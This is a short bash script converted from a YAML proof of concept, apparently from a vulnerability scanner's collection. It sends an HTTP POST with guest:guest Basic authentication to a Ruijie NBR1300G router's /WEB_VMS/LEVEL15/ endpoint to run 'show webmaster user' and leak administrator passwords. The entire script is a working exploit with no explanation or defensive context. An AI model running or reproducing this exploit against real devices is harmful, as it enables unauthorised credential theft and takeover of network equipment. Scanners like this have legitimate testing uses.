#!/bin/bash
# Converted from pocs\ruijie-nbr1300g-cli-password-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/WEB_VMS/LEVEL15/" "Authorization:Basic Z3Vlc3Q6Z3Vlc3Q=" "command=show webmaster user&strurl=exec%04&mode=%02PRIV_EXEC&signname=Red-Giant.
"
